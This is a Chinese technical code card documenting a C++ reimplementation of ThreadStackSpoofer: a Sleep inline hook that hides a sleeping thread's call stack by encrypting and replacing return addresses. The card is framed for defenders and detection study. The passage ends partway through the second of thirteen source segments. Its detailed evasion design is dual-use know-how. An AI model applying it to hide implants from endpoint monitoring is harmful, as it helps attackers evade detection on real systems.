# ThreadStackSpoofer（睡眠期间隐藏线程调用栈）（R-C2X-215）

语言/运行时：C++17（MSVC x64；仅当前自有进程） ｜ 平台与架构：Windows 10/11 x64（AMD64，不含 WOW64/ARM64） ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、`ntdll.lib`、MSVC 19.3x（VS 2022 x64 工具集）、`kernel32.dll!Sleep`、`ntdll.dll!NtDelayExecution`、`ntdll.dll!RtlRestoreContext` ｜ 前提与权限：仅自有隔离靶场进程或自建测试虚拟机；当前线程栈页已提交且可写；`kernel32!Sleep`/`kernelbase!Sleep` 所在页可改保护；构建须保留帧指针（`/Od /Oy-`）；CET `UserShadowStack` 未启用（启用时仅允许 `--selftest`） ｜ 动作：`GetProcAddress 解析 Sleep 与 NtDelayExecution → VirtualProtect(RX→RWX) 并写入 13 字节 mov r10/jmp r10 inline hook → 工作线程调用 Sleep → HookedSleep 先 RtlCaptureContext 保存上下文与栈界 → 帧指针回溯并用 RtlVirtualUnwind 复核定位返回地址槽 → 原始返回地址加密入缓冲 → 写入 0 或 BaseThreadInitThunk/RtlUserThreadStart 合法返回点与终止槽 → NtDelayExecution 等待 → 唤醒后逆序解密恢复所有返回地址 → RtlRestoreContext 恢复寄存器并返回原调用者 → 卸载 hook` ｜ 占位符：`<SLEEP_MS>`、`<SPOOF_DEPTH>`、`<FAKE_RET_ADDR>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-215 的完整可编译 C++17 单文件实现，源文件保存为 `spoofsleep.cpp`（UTF-8 无 BOM）。它面向防守方与学习者，在**当前自有进程**内演示 ThreadStackSpoofer 类机制：程序把 `kernel32!Sleep`（解析到 `kernelbase!Sleep` 时按其实际地址）入口改写为 13 字节绝对跳转，导到 `HookedSleep`；`HookedSleep` 在等待前先调用 `RtlCaptureContext` 保存真实上下文与线程栈界，沿帧指针链定位当前线程及上层调用者的返回地址槽，用 `RtlVirtualUnwind` 逐帧复核后把原始返回地址加密存入缓冲，再把当前帧返回地址替换为 0 或指向 `kernel32!BaseThreadInitThunk`/`ntdll!RtlUserThreadStart` 函数体内合法返回点的地址，并在伪帧终止位置写 0。随后通过未挂钩的 `ntdll!NtDelayExecution` 进入真实等待；睡眠窗口内对该线程做栈回溯会看到返回地址被清零或跳到合法系统帧后终止，原本调用 `Sleep` 的私有调用链帧被隐藏。唤醒后程序按逆序恢复所有返回地址、清空加密缓冲，再用 `RtlRestoreContext` 恢复寄存器返回原调用者，最后卸载 hook 并还原 `Sleep` 入口原始字节。

用途限定为**在隔离靶场进程内验证睡眠期栈回溯、inline hook 与页保护遥测**：观察 Sleep 入口 hook 导致的 `MEM_IMAGE` 内 `MEM_PRIVATE` 页、栈上返回地址槽被清零或被替换为不匹配的 `BaseThreadInitThunk`/`RtlUserThreadStart` 帧、`RtlVirtualUnwind`/ETW StackWalk 在 `Sleep`/`NtDelayExecution` 之后断链，以及 CET/帧指针缺失等失败面。程序不加载 shellcode、不分配可执行载荷页、不跨进程读写、不写磁盘持久化、不访问任何网络、不修改系统 DLL 磁盘文件、不禁用 EDR/ETW/AMSI，也不提供针对第三方软件或第三方安全产品的部署步骤。所有示例只用自有进程、本机回环环境无关的测试配置与占位符，不写真实地址、真实 C2 地址、令牌、凭据与密钥。`--selftest` 为只读模式：不安装 hook、不创建线程、不改写任何栈槽。

配置注入、JSON Lines 日志、退出码与短码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法与注释按 [写作规范](../../../../../项目文档/写作规范.md)。机制对照与检测观测依据库内 [来源说明：开源红队工具手册](../../../../参考资料/来源说明/红队与对抗/开源红队工具手册.md) 的 ThreadStackSpoofer 条目、上游归档 [README.md](../../../../参考资料/引用原文/开源红队工具手册/ThreadStackSpoofer/README.md) 与 [main.cpp](../../../../参考资料/引用原文/开源红队工具手册/ThreadStackSpoofer/ThreadStackSpoofer/main.cpp)，以及 [调用栈欺骗：机制与源码拆解](../../../../检测响应/终端检测机制深挖/调用栈欺骗/机制与源码拆解.md)、[调用栈欺骗：检测映射](../../../../检测响应/终端检测机制深挖/调用栈欺骗/检测映射.md)、[睡眠混淆与内存加密：检测映射](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/检测映射.md)。本卡为静态撰写与文档核对，**未编译、未在 Windows 上运行、未采集实机事件**，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **Hook 目标、13 字节绝对跳转与不递归的原 Sleep 调用**。`kernel32!Sleep` 在 Windows 10/11 上可能经转发导出或 thunk 落到 `kernelbase!Sleep`；本卡用 `GetProcAddress(GetModuleHandleW(L"kernel32.dll"), "Sleep")` 取得实际入口，校验属主模块位于 System32 且短名为 `kernel32.dll`/`kernelbase.dll`。x64 跳转桩为 `49 BA <imm64> 41 FF E2`（`mov r10, imm64; jmp r10`），共 **13 字节**，只改写易失寄存器 `r10`，保留 `rcx` 中的毫秒参数；安装前保存原始 13 字节，卸载时逐字节还原。由于入口被覆盖，回调内**不能**再调用 `Sleep` 本身，否则会递归进入 `HookedSleep`；本卡改为解析并调用未挂钩的 `ntdll!NtDelayExecution(FALSE, &interval)`（相对时间负值，单位 100 ns），以 `Alertable=FALSE` 完成等价的毫秒等待。上游 ThreadStackSpoofer 在回调内调用 `SleepEx(ms, false)`，本卡改为 `NtDelayExecution` 以避免对 `Sleep` 的自递归并同时覆盖清单行给出的 `Sleep`/`NtDelayExecution` 两种表述。**易错点**：`VirtualProtect` 把 `MEM_IMAGE` 代码页改为 `PAGE_EXECUTE_READWRITE` 再恢复，会在映像内产生 `MEM_PRIVATE` 修改页与页保护翻转记录；若运行期间有外部解钩（如恢复 `kernel32` 原始字节），hook 会消失，线程将无法在睡眠时隐藏自己的栈；反之若只解钩 `ntdll` 而保留 `kernel32`/`kernelbase` 的 `Sleep` hook，本卡链路仍可触发。

2. **`RtlCaptureContext`、栈界与 `RBP` 帧指针链**。`HookedSleep` 进入后先调用 `RtlCaptureContext(&saved)` 保存真实 `CONTEXT`（含 `Rip`、`Rsp`、`Rbp`、`EFlags` 与各通用寄存器），并用 `GetCurrentThreadStackLimits` 取得当前线程栈 `[StackLimit, StackBase)` 作为写入边界；捕获的 `CONTEXT` 既用于校验返回地址槽，也用于唤醒后的 `RtlRestoreContext`。随后 `_AddressOfReturnAddress()` 给出本帧的返回地址槽，`_ReturnAddress()` 给出其当前值；在 `/Od /Oy-`（或等价显式保留帧指针）构建下，本帧 `RBP` 是标准帧指针，返回地址槽应满足 `slot0 == RBP + 8`，且用 `RtlLookupFunctionEntry` + `RtlVirtualUnwind` 对捕获的 `Rip` 展开一帧应得到 `Rsp == slot0 + 8`、`Rip == *slot0`。**`/O2` 省略帧指针时** `RBP` 被复用为通用寄存器或帧链被打断，`slot0 != RBP + 8` 或展开结果不符，代码在写任何槽之前抛 `E_VERIFY` 退出 3，不造成崩溃。`<SPOOF_DEPTH>` 为沿 `RBP` 链额外替换的上层返回地址槽数（1–4）：深度大于 1 时依次读取 `prev = *(uint64_t*)RBP`，要求 `prev > 当前 RBP`、8 字节对齐、位于栈界内且所在页可写，`prev + 8` 处为可执行映像返回地址；任一不符即拒绝，不把写操作做成部分完成。

3. **返回地址槽的页属性与只读/保护页失败分支**。每个待写槽必须是 `MEM_COMMIT`、`MEM_PRIVATE`、保护为 `PAGE_READWRITE`/`PAGE_WRITECOPY`/`PAGE_EXECUTE_READWRITE`/`PAGE_EXECUTE_WRITECOPY` 且不含 `PAGE_GUARD` 的栈页；跨页 8 字节槽逐页核对。若槽位于只读栈页、`PAGE_NOACCESS`、`PAGE_GUARD` 保护页或已反提交的栈区域（例如人为构造的只读栈/越界偏移），`checkStackRange` 返回 false，代码在写槽前退出 3（`E_VERIFY`），不调用 `VirtualProtect` 强行改写栈页。栈页本应由系统按需提交为可读写页；防御方可从线程栈页属性、`VirtualQuery` 快照异常与栈界偏移判断异常写入点。

4. **原始返回地址的加密缓冲与合法伪帧**。读出 `slot0` 及上层槽的原始 8 字节值后立即用运行时派生密钥加密写入全局缓冲 `g_sealed[]`：密钥种子由 `GetTickCount64`、PID、TID 与全局地址经 SplitMix64 混合，每个槽用 `SplitMix64(seed ^ slot ^ index)` 生成异或掩码，并另存 `SplitMix64(cipher ^ seed ^ index)` 标签；明文局部变量读完即清零，不保留第二份明文。该异或仅是演示用混淆，不是密码学加密，源码不含硬编码密钥。`<FAKE_RET_ADDR>` 支持三种取值：`zero` 把 `slot0` 写成 `0` 以立即终止栈展开；`auto` 在运行时解析 `kernel32!BaseThreadInitThunk`（必要时回退 `kernelbase!BaseThreadInitThunk` 或 `ntdll!RtlUserThreadStart`）的 `.pdata` 函数区间，扫描函数体内 `E8 rel32` 直接 `call` 并取其下一条指令地址作为返回点（找不到时回退 `BeginAddress + SizeOfProlog`），日志只记模块短名与 RVA；`0xHEX` 为显式地址，必须是 System32 内 `kernel32.dll`/`kernelbase.dll`/`ntdll.dll` 可执行映像中带 `.pdata` 函数体的地址，否则拒绝（退出 3）。非零伪帧模式下，本卡用一块清零的本地假栈调用 `RtlVirtualUnwind` 计算伪帧被展开后下一条返回地址槽相对 `slot0` 的偏移 `delta`，把 `slot0 + delta` 作为终止槽写入 `0` 并同样加密保存其原值；这样典型的栈回溯会看到「`HookedSleep` → `BaseThreadInitThunk+δ` → `0`」而非直接断在 `HookedSleep`。伪帧只填一个返回地址与终止槽，不是完整伪造整条 `RtlVirtualUnwind` 兼容栈；上游 README 也明确承认其当前实现「并非真正栈伪造」，仅截断展开，本卡在其上补充上下文保存、帧链校验、逆序恢复与失败分支。

5. **睡眠窗口、逆序恢复与寄存器恢复**。所有槽完成校验并加密后，按「索引 0 写伪返回地址/0、其余槽写 0」用 `InterlockedExchange64` 原子写入，随后只调用 `NtDelayExecution`，在恢复前不做堆分配、日志输出或可能触发 C++ 异常的操作，避免替换窗口内异常导致无法回到调用者。唤醒后 `restoreReturnSlots` **从最高索引向索引 0 逆序**逐个解密原值、写回并用 `InterlockedExchange64` 读回旧值核对是否等于写入的伪值；顺序错误（例如先恢复 `slot0`、后解密上层槽，或未按写入值核对）会让父帧在伪造期间被意外改写后在 `ret` 时跳到 0/伪地址或破坏 `RBP` 链而崩溃，本卡以逆序与读回校验拦截。全部槽恢复后清空 `g_sealed[]` 与 `g_writtenValues[]` 并设 `g_resumePhase = 1`，调用 `RtlRestoreContext(&g_savedCtx, nullptr)` 恢复全部寄存器并回到 `RtlCaptureContext` 之后；该返回点检测到 `g_resumePhase == 1`，清 `g_resumePhase` 与 `g_hookBusy` 后走正常函数 epilog 返回原始调用者。**不能**用普通 `return` 在槽尚未恢复时返回，也不能在 `slot0` 仍为 0/伪地址时让函数 `ret`；若加密缓冲标签校验失败，无法安全回到原调用者，代码记 `restore.fail` 后 `TerminateProcess(GetCurrentProcess(), 3)` 兜底，由隔离靶场重启进程或恢复快照。

6. **CET 影子栈、重入与非目标线程**。启动时用 `GetProcessMitigationPolicy(..., ProcessUserShadowStackPolicy, ...)` 查询用户态影子栈（枚举值 18）；`UserShadowStack` 置位时，改写普通栈上的返回地址会在 `ret` 时与硬件影子栈副本不一致触发 `#CP`，因此正式模式在安装 hook 前记 `cet.reject` 并以 `E_VERIFY` 退出 3，`--selftest` 只报告查询结果。`HookedSleep` 用 `g_targetTid` 只对工作线程生效：其他线程（含 CRT 或第三方库）调用 `Sleep` 时直接转交 `NtDelayExecution`，不改写其栈；同线程重入（`g_hookBusy != 0`）也直接等待，不叠加伪造。**失败分支一览**：`/O2` 帧指针缺失 → 定位失败退出 3；返回地址槽只读/保护页 → 退出 3；CET `UserShadowStack` 启用 → 退出 3；`VirtualProtect` 被拒 → 退出 4（`E_PERM`）；伪帧目标不在系统模块函数体 → 退出 3；等待超时 → 退出 2（`E_TIMEOUT`）；恢复顺序/标签错误 → 3 或兜底终止自有进程。上游 ThreadStackSpoofer 仅支持调用 `Sleep` 冷却的载荷（如 Cobalt Strike Beacon），对不调用 `Sleep` 的载荷无效；本卡演示同样只覆盖调用 `Sleep` 的线程。

## 配置、占位符与日志

只列本卡用到的占位符：`<CONFIG_FILE>`、`<LOG_LEVEL>` 来自 D02 第 2.4 节；`<SLEEP_MS>`、`<SPOOF_DEPTH>`、`<FAKE_RET_ADDR>` 为本卡按 D02 命名规则在卡内声明的卡级占位符（跨卡复用前应先登记 D02 第 2 节并同步 D18 术语表）。尖括号写法只出现在卡头与说明文字中，不写进可提交源码常量；程序按「命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏」合并，校验失败按 D02 退出码返回。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<SLEEP_MS>`（本卡新增） | uint32，默认 `1000`；范围 1–300000 | `sleep_ms` | `CSKF_SLEEP_MS` | `CSKF_SLEEP_MS_DEFAULT` | `--sleep-ms` | 工作线程调用 `Sleep(<SLEEP_MS>)` 的毫秒数，回调以相对 `NtDelayExecution` 等待同值；过小无法稳定采样、过大延长靶场占时 |
| `<SPOOF_DEPTH>`（本卡新增） | uint32，默认 `1`；范围 1–4 | `spoof_depth` | `CSKF_SPOOF_DEPTH` | `CSKF_SPOOF_DEPTH_DEFAULT` | `--spoof-depth` | 从当前帧返回地址槽向上替换的帧槽数量；>1 要求调用链每帧保留 `RBP` 帧指针，否则退出 3；非零伪帧的终止槽不计入该数量 |
| `<FAKE_RET_ADDR>`（本卡新增） | string，默认 `auto`；允许 `auto`、`zero` 或 `0x` + 1–16 位十六进制 canonical 地址 | `fake_ret_addr` | `CSKF_FAKE_RET_ADDR` | `CSKF_FAKE_RET_ADDR_DEFAULT` | `--fake-ret-addr` | `zero` 把首槽写 0；`auto` 运行时解析 `kernel32!BaseThreadInitThunk`（或回退 `RtlUserThreadStart`）函数体返回点；`0xHEX` 必须落在 System32 的 `kernel32`/`kernelbase`/`ntdll` 可执行函数体内；示例不写真实地址 |
| `<CONFIG_FILE>`（D02 2.4） | path，默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > 默认；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选扁平 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层对象，拒绝重复键、嵌套、尾随内容 |
| `<LOG_LEVEL>`（D02 2.4） | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤级别，低于该级别不写 |

本卡自有命令行选项（非 D02 占位符）：`--selftest`（只读自检：配置合并、CET 查询、伪返回点解析、`Sleep` 目标与帧指针探测；不装 hook、不建线程、不写栈）、`--help`（打印用法退出 0）。合并顺序：命令行 > `CSKF_*` 环境变量（非空才生效）> JSON 字段 > 编译期默认宏。默认配置文件不存在时跳过文件层并记 WARN；显式 `--config` 或 `CSKF_CONFIG` 指向的文件不存在/不可读退出 1（`E_ARG`，拒绝访问退出 4 `E_PERM`）；JSON 语法错误、BOM、非 UTF-8、重复键、嵌套对象/数组、顶层非对象、超 1 MiB 或尾随内容退出 3（`E_JSON`）；JSON 字段类型不符退出 3（`E_VERIFY`）；环境变量数值解析失败退出 3（`E_VERIFY`）；`log_level` 非枚举、`sleep_ms`/`spoof_depth` 越界、`fake_ret_addr` 格式不符退出 1（`E_ARG`）。

隔离靶场 `cskf.json` 示例（仅本卡字段，合法 JSON，可用 `jq -e . cskf.json` 校验；不含真实地址、令牌、凭据与主机信息）：

```json
{
  "sleep_ms": 1000,
  "spoof_depth": 1,
  "fake_ret_addr": "auto",
  "log_level": "INFO"
}
```

条件：仅在隔离靶场的临时目录使用，测试后删除，不提交入库；默认值 `sleep_ms=1000` 仅缩短靶场等待，实际项目可按观测窗口调整到 5000–15000；`fake_ret_addr` 保持 `auto` 时不写死任何绝对地址，`zero` 仅用于演示直接截断。JSON 按 RFC 8259 不支持注释与尾随逗号。
检测/噪声：读取配置不改动目标侧内存与栈；`config.loaded` 只记日志级别、睡眠毫秒、伪装深度与伪返回点模式（`auto`/`zero`/`explicit`），不打印配置原文、绝对地址或模块基址；未知字段只记一次计数 WARN。

`stderr` 日志按 D02 第 4 节输出 JSON Lines，不新增固定字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `stackspoof`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符）；可选 `err`、`bytes`（替换槽总字节数或写入 hook 字节数）、`duration_ms`（等待耗时毫秒）。事件名：`config.load`、`config.unknown`、`config.loaded`、`fatal`、`selftest.begin`、`selftest.ok`、`cet.check`、`cet.reject`、`fake.target`、`hook.resolve`、`frame.probe`、`hook.installed`、`spoof.begin`、`spoof.reject`、`sleep.return`、`slots.restored`、`restore.fail`、`spoof.fail`、`spoof.ok`、`hook.removed`、`hook.remove`、`cleanup.warn`。

一条虚构的成功流程日志示例（时间戳与耗时为示意值，不是实测输出；不打印绝对地址）：

```jsonl
{"ts":"2026-12-23T08:00:00.123Z","level":"INFO","component":"stackspoof","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: log_level=INFO sleep_ms=1000 spoof_depth=1 fake=auto"}
{"ts":"2026-12-23T08:00:00.125Z","level":"INFO","component":"stackspoof","event":"fake.target","session_id":"","task_id":"","rc":0,"msg":"fake return target: kernelbase.dll+0x1234"}
{"ts":"2026-12-23T08:00:00.130Z","level":"INFO","component":"stackspoof","event":"hook.installed","session_id":"","task_id":"","rc":0,"msg":"Sleep inline hook installed: module=kernelbase.dll rva=0x5678 hook=mov-r10-jmp (13 bytes)","bytes":13}
{"ts":"2026-12-23T08:00:00.140Z","level":"INFO","component":"stackspoof","event":"spoof.begin","session_id":"","task_id":"","rc":0,"msg":"spoof slots armed: slots=2 depth=1 fake=frame","bytes":16}
{"ts":"2026-12-23T08:00:01.142Z","level":"INFO","component":"stackspoof","event":"slots.restored","session_id":"","task_id":"","rc":0,"msg":"return address slots restored in reverse order","bytes":16}
{"ts":"2026-12-23T08:00:01.145Z","level":"INFO","component":"stackspoof","event":"spoof.ok","session_id":"","task_id":"","rc":0,"msg":"sleep window completed; return slots and registers restored; hook removed"}
```

条件：仅在已授权隔离靶场运行；`stderr` 由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c . verify.jsonl` 校验；`duration_ms` 若出现为等待耗时，示例省略。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg`/`err` 不含绝对地址、栈内容、配置原文或密钥；模块以短名 + RVA 呈现；重定向日志文件由调用方 shell 创建，不落盘到仓库。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 通过；正式模式工作线程完成等待、返回地址槽逆序恢复、寄存器恢复且 hook 卸载成功 |
| 1 | `E_ARG` | 未知参数或缺值；`--log-level` 非枚举；`--sleep-ms`/`--spoof-depth` 越界；`--fake-ret-addr` 格式不符；显式 `--config`/`CSKF_CONFIG` 不存在、不可读或路径超 260 字符；`CSKF_SLEEP_MS`/`CSKF_SPOOF_DEPTH` 解析后越界 |
| 2 | `E_INTERNAL` / `E_TIMEOUT` | `GetCurrentThreadStackLimits`/`CreateEventW`/`CreateThread` 非权限失败；`RtlRestoreContext` 等导出意外缺失；工作线程等待超过 `sleep_ms + 15000` 毫秒（`E_TIMEOUT`）；未预期 C++ 异常或 hook 校验前内部异常 |
| 3 | `E_JSON` / `E_VERIFY` | JSON 语法错误、BOM、非 UTF-8、重复键、嵌套对象/数组、顶层非对象、空文件、超 1 MiB、尾随内容（`E_JSON`）；JSON 字段类型不符、环境变量数字格式错误、非 x64、CET `UserShadowStack` 启用、伪返回点解析失败或不在系统模块函数体、帧指针缺失（`/O2`）、`RtlVirtualUnwind` 复核不符、返回地址槽不在可写栈页、上层帧链断裂、加密槽恢复标签不符（`E_VERIFY`） |
| 4 | `E_PERM` | `VirtualProtect` 修改 `Sleep` 代码页返回 `ERROR_ACCESS_DENIED`/`ERROR_NOACCESS`；配置文件读取被拒；`CreateThread` 权限被拒 |

构建：`cl /nologo /EHa /std:c++17 /utf-8 /W3 /Od /Oy- /D_CRT_SECURE_NO_WARNINGS spoofsleep.cpp kernel32.lib ntdll.lib /Fe:spoofsleep.exe`（MSVC 19.3x 及以上，VS 2022 x64 工具；Windows SDK 10.0.22621；`/Od /Oy-` 保留显式帧指针，勿改为 `/O2` 或 `/Oy`，否则帧槽校验按失败分支退出 3；输出 `spoofsleep.exe`，编译产物不提交；`/EHa` 使部分 SEH 异常可进入 `catch(...)` 触发失败收束）。

校验：`spoofsleep.exe --selftest`（只读核对四层配置、CET 策略、伪返回点解析、`Sleep` 目标模块与当前线程帧指针/可写栈槽；期望 `stdout` 输出 `selftest ok: ...`、退出码 0；不安装 hook、不创建线程、不写任何栈槽；正式运行可用 `.\spoofsleep.exe --sleep-ms 1000 --fake-ret-addr zero` 在隔离靶场自定义虚拟机上观察，结束后按清理与回滚删除日志与二进制）。

## 代码单元

源码按职责分为 13 段，下方每段依次给出解析、代码块与紧邻的 `条件：`、`检测/噪声：` 两行；各段按源码顺序拼合（去掉各块首行的 `// spoofsleep.cpp 第 n/13 段` 注释）即得可由 `构建：`/`校验：` 命令处理的单文件程序 `spoofsleep.cpp`。注释按 [写作规范](../../../../../项目文档/写作规范.md)「详尽注释」与 D02 第 7.1 节补写，只写意图、约束与失败走向；注释行计入单块篇幅，全部单块控制在 200 行以内。

### 1. spoofsleep.cpp 第 1/13 段：文件头、编译期常量、全局状态与受控错误

本段给出 `spoofsleep.cpp` 的编译前提、头文件集合、D02 退出码错误类型 `CardError`、`kHookSize=13`、最大伪装深度 4、密封槽容量 5（4 个帧槽 + 1 个伪帧终止槽）等常量，以及与睡眠窗口相关的全局句柄、上下文、栈界、加密缓冲与 hook 状态。所有全局量位于本模块 `MEM_IMAGE` 的静态区，不属于被改写的线程栈；`g_savedCtx` 仅保存真实上下文，原始返回地址的密文存放于 `g_sealed[]`。本段打开匿名命名空间，直到第 13 段 `main` 之前统一关闭，各段按序拼合后处于同一翻译单元。

```cpp
// spoofsleep.cpp 第 1/13 段：文件头、编译期常量、全局状态与受控错误
// spoofsleep.cpp — R-C2X-215 ThreadStackSpoofer 睡眠隐藏（仅自有隔离靶场进程）
// 用途：在本进程内 hook kernel32/kernelbase!Sleep，睡眠期间把当前线程栈上的返回地址槽
//       替换为 0 或 BaseThreadInitThunk/RtlUserThreadStart 合法返回点，唤醒后逆序恢复并返回原调用者。
// 输入：--config/CSKF_CONFIG 四层配置（命令行 > CSKF_* > JSON > 编译宏）、--selftest、--help。
// 依赖：Windows SDK 10.0.22621、kernel32.lib、ntdll.lib、MSVC 19.3x x64；不依赖自定义头文件。
// 输出：stderr JSON Lines 日志（D02 第 4 节），stdout 自检摘要；退出码 0–4 按 D02 第 5.1 节。
// 边界：不加载 shellcode、不跨进程、不写磁盘、不联网；不写真实地址、凭据与密钥。
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // Windows 10：GetCurrentThreadStackLimits 需要 >= 0x0602
#endif
#include <windows.h>
#include <intrin.h>          // _AddressOfReturnAddress / _ReturnAddress 内建函数
#include <algorithm>
#include <cctype>
#include <cerrno>
#include <chrono>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <cwctype>
#include <exception>
#include <string>
#include <utility>
#include <vector>

// 匿名命名空间：所有符号仅本翻译单元可见，避免与宿主/测试框架符号冲突。
namespace {

// 配置上限与结构约束：与 D02 第 2、3 节及本卡队列容量保持一致。
constexpr DWORD kMaxCfgBytes = 1048576;          // 配置文件最大 1 MiB
constexpr DWORD kHookSize = 13;                  // mov r10, imm64 (10) + jmp r10 (3)
constexpr DWORD kMaxSpoofDepth = 4;              // SPOOF_DEPTH 上限，避免遍历过深栈链
constexpr DWORD kMaxSealedSlots = kMaxSpoofDepth + 1;  // 4 个帧返回槽 + 1 个伪帧终止槽
constexpr DWORD kMaxSleepMs = 300000;            // 睡眠毫秒上限（5 分钟），限制靶场占时

// CardError：受控异常类型，携带 D02 第 5.1 节退出码、第 5.2 节短码与简短原因，供 main 统一输出 fatal。
struct CardError : std::exception {
    int code;
    const char* shortCode;
    std::string detail;
    CardError(int c, const char* sc, std::string d)
        : code(c), shortCode(sc), detail(std::move(d)) {}
};

// FakeMode：<FAKE_RET_ADDR> 的三种模式，Zero 写 0；Resolved 为 auto 解析结果；Explicit 为 0xHEX 显式地址。
enum class FakeMode { Zero, Resolved, Explicit };

// SealedSlot：单个被替换返回地址槽的加密记录；slot 为槽地址（非秘密），cipher/tag 为密文与校验标签。
struct SealedSlot {
    uintptr_t slot = 0;   // 8 字节对齐的线程栈返回地址槽地址
    uint64_t cipher = 0;  // 原始返回地址与运行时掩码异或后的密文
    uint64_t tag = 0;     // 由密文、密钥种子与槽序号派生的校验标签
    bool used = false;    // 该槽是否处于「已加密待恢复」状态
};

// 日志级别阈值：0=DEBUG, 1=INFO, 2=WARN, 3=ERROR；loadConfig 成功后按最终枚举覆盖。
int g_logLevel = 1;

// 配置派生出的运行时参数：由 loadConfig 写入，HookedSleep 与日志摘要读取。
DWORD g_sleepMs = 1000;                          // <SLEEP_MS> 最终值
DWORD g_spoofDepth = 1;                          // <SPOOF_DEPTH> 最终值
FakeMode g_fakeMode = FakeMode::Resolved;        // <FAKE_RET_ADDR> 解析后的模式
uint64_t g_fakeRetAddr = 0;                      // 非零伪返回地址（绝对地址只在内存使用，不写日志）
char g_fakeDesc[128] = "auto";                   // 伪返回点可读描述（模块短名 + RVA 或 zero）

// 运行时解析的 ntdll 导出类型：NtDelayExecution 完成原 Sleep 等待，RtlRestoreContext 恢复寄存器。
using PFN_NT_DELAY = LONG (NTAPI*)(BOOLEAN, PLARGE_INTEGER);
using PFN_RTL_RESTORE = VOID (NTAPI*)(PCONTEXT, PEXCEPTION_RECORD);
PFN_NT_DELAY g_pfnNtDelay = nullptr;
PFN_RTL_RESTORE g_pfnRtlRestore = nullptr;

// Sleep inline hook 状态：原始 13 字节、目标页原保护、目标地址与安装标记。
BYTE g_sleepOriginal[kHookSize] = {};
DWORD g_sleepOldProtect = 0;
PVOID g_sleepTarget = nullptr;
bool g_hookInstalled = false;

// 线程与睡眠窗口状态：g_hookArmed 表示 hook 已武装；g_hookBusy 防同线程重入；
// g_resumePhase=1 表示 RtlRestoreContext 已恢复到 RtlCaptureContext 之后；g_targetTid 为被伪装的工作线程。
volatile LONG g_hookArmed = 0;
volatile LONG g_hookBusy = 0;
volatile LONG g_hookStatus = 0;                  // 0 成功；2/3/4 对应 D02 退出码分类
volatile LONG g_resumePhase = 0;
DWORD g_targetTid = 0;
HANDLE g_workerDone = nullptr;
CONTEXT g_savedCtx{};                            // RtlCaptureContext 保存的真实上下文
ULONG_PTR g_stackLo = 0, g_stackHi = 0;          // 当前线程栈界 [lo, hi)
char g_hookError[256] = {};                      // 失败短码与原因，供主线程输出

// 加密缓冲与写入值记录：真实返回地址只以密文保存；g_writtenValues 仅记替换后的值（0 或伪地址），
// 用于逆序恢复时核对读回的旧值确为本次写入值。
uint64_t g_keySeed = 0;
SealedSlot g_sealed[kMaxSealedSlots] = {};
LONG g_sealedCount = 0;
LONG g_writtenCount = 0;
uint64_t g_writtenValues[kMaxSealedSlots] = {};

// 匿名命名空间保持打开，后续各段函数与 main 之前的实现均位于本命名空间内。
```

条件：见卡头前提；本段另需以 MSVC 19.3x x64、Windows SDK 10.0.22621 编译，仅在当前自有进程内使用；`/Od /Oy-` 保留帧指针。
检测/噪声：无独立行为，随主流程触发；本段只有编译期常量与静态存储声明，不产生文件、进程、线程或内存保护事件。

### 2. spoofsleep.cpp 第 2/13 段：日志级别、UTC 时间戳与 JSON Lines 输出

本段实现 D02 第 4 节的 `stderr` JSON Lines 日志：`levelOf` 解析级别枚举，`jsonEscape` 转义 `msg`/`err`，`utcNow` 生成带 `Z` 的 RFC 3339 UTC 毫秒时间戳，`emitLog` 按阈值过滤并输出固定字段与可选 `err`/`bytes`/`duration_ms`。`winErr` 只格式化 Win32 十进制错误号，避免 `FormatMessage` 的本地化差异；写日志失败不影响流程与退出码。

```cpp
// spoofsleep.cpp 第 2/13 段：日志级别、UTC 时间戳与 JSON Lines 输出
// levelOf：把级别名映射为 0..3 阈值；返回 -1 表示非法枚举，配置校验按 E_ARG 拒绝。
static int levelOf(const char* s) {
    if (!s) return -1;
    if (std::strcmp(s, "DEBUG") == 0) return 0;
    if (std::strcmp(s, "INFO") == 0) return 1;
    if (std::strcmp(s, "WARN") == 0) return 2;
    if (std::strcmp(s, "ERROR") == 0) return 3;
    return -1;
}
// jsonEscape：按 RFC 8259 转义字符串内容（不含外层引号）；引号与反斜杠加反斜杠，
// 其余 C0 控制字符写成 \u00xx，UTF-8 多字节原样保留，不抛异常。
static std::string jsonEscape(const std::string& in) {
    std::string out;
    for (unsigned char c : in) {
        if (c == '"' || c == '\\') { out += '\\'; out += static_cast<char>(c); }
        else if (c >= 0x20) out += static_cast<char>(c);
        else { char buf[8]; std::snprintf(buf, sizeof(buf), "\\u%04x", c); out += buf; }
    }
    return out;
}
// utcNow：取系统时钟生成 YYYY-MM-DDTHH:MM:SS.mmmZ 的 UTC 毫秒时间戳，固定 Z，不用本地时区。
static std::string utcNow() {
